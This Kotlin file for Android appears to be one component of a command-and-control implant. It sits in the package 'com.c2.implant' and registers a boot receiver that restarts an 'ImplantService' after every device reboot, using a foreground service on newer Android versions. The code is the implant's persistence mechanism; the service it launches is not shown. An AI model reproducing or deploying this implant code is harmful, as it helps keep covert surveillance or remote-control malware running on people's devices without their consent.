package com.c2.implant

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val i = Intent(ctx, ImplantService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            ctx.startForegroundService(i)
        } else {
            ctx.startService(i)
        }
    }
}
